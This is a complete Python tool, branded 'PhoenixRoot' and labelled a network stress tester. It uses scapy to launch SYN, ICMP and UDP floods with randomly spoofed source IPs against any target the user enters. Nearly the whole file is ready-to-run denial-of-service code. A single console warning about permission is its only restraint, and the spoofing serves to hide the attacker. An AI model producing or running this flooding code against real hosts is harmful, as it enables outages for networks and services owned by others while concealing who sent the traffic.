import os
import sys
import time
import argparse
import random
from scapy.all import IP, TCP, ICMP, UDP, send
from rich.console import Console
from rich.text import Text
from rich.progress import Progress, SpinnerColumn, TextColumn

console = Console()

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    clear()
    message = "Welcome Mr. fury577"
    colors = ["red", "gold1"]
    styled_text = Text()
    for i, char in enumerate(message):
        color = colors[i % 2]
        styled_text.append(char, style=f"bold {color}")
        console.print(styled_text, end="\r", soft_wrap=True)
        time.sleep(0.02)
    console.print("\n")
    time.sleep(0.3)
    console.rule("[bold red]PhoenixRoot Network Stress Tester (DoS)")

def syn_flood(target_ip, target_port):
    console.print(f"[bold yellow][*] Starting SYN Flood on {target_ip}:{target_port}...[/bold yellow]")
    try:
        while True:
            # Generate random IP and source port
            src_ip = ".".join(map(str, (random.randint(0, 255) for _ in range(4))))
            src_port = random.randint(1024, 65535)
            
            # Create SYN packet
            ip_packet = IP(src=src_ip, dst=target_ip)
            tcp_packet = TCP(sport=src_port, dport=target_port, flags="S")
            
            # Send packet
            send(ip_packet/tcp_packet, verbose=False)
    except KeyboardInterrupt:
        console.print("\n[bold red][!] SYN Flood stopped.[/bold red]")

def icmp_flood(target_ip):
    console.print(f"[bold yellow][*] Starting ICMP (Ping) Flood on {target_ip}...[/bold yellow]")
    try:
        while True:
            src_ip = ".".join(map(str, (random.randint(0, 255) for _ in range(4))))
            ip_packet = IP(src=src_ip, dst=target_ip)
            icmp_packet = ICMP()
            send(ip_packet/icmp_packet, verbose=False)
    except KeyboardInterrupt:
        console.print("\n[bold red][!] ICMP Flood stopped.[/bold red]")

def udp_flood(target_ip, target_port):
    console.print(f"[bold yellow][*] Starting UDP Flood on {target_ip}:{target_port}...[/bold yellow]")
    try:
        while True:
            src_ip = ".".join(map(str, (random.randint(0, 255) for _ in range(4))))
            src_port = random.randint(1024, 65535)
            ip_packet = IP(src=src_ip, dst=target_ip)
            udp_packet = UDP(sport=src_port, dport=target_port)
            payload = "X" * 1024  # 1KB payload
            send(ip_packet/udp_packet/payload, verbose=False)
    except KeyboardInterrupt:
        console.print("\n[bold red][!] UDP Flood stopped.[/bold red]")

def main():
    parser = argparse.ArgumentParser(description="PhoenixRoot DoS Tool - Network Stress Testing")
    parser.add_argument("-t", "--target", help="Target IP address")
    parser.add_argument("-p", "--port", type=int, help="Target port (for SYN/UDP floods)")
    parser.add_argument("-m", "--mode", choices=["syn", "icmp", "udp"], help="Attack mode")
    args = parser.parse_args()

    banner()

    if not args.target:
        console.print("[bold yellow][?] Enter target IP: [/bold yellow]", end="")
        target = input()
    else:
        target = args.target

    if not args.mode:
        console.print("\n[bold cyan]Attack Modes:[/bold cyan]")
        console.print("1. SYN Flood (TCP)")
        console.print("2. ICMP Flood (Ping)")
        console.print("3. UDP Flood")
        choice = input("\n[?] Select mode (1-3): ")
        mode_map = {"1": "syn", "2": "icmp", "3": "udp"}
        mode = mode_map.get(choice, "syn")
    else:
        mode = args.mode

    if mode in ["syn", "udp"] and not args.port:
        console.print("[bold yellow][?] Enter target port: [/bold yellow]", end="")
        port_input = input()
        port = int(port_input) if port_input else 80
    else:
        port = args.port or 80

    console.print(f"\n[bold red][!] WARNING: Only use this on systems you own or have permission to test.[/bold red]")
    console.print(f"[bold cyan][*] Target: {target} | Mode: {mode.upper()} | Port: {port}[/bold cyan]")
    input("[?] Press Enter to start (Ctrl+C to stop)...")

    if mode == "syn":
        syn_flood(target, port)
    elif mode == "icmp":
        icmp_flood(target)
    elif mode == "udp":
        udp_flood(target, port)

if __name__ == "__main__":
    main()
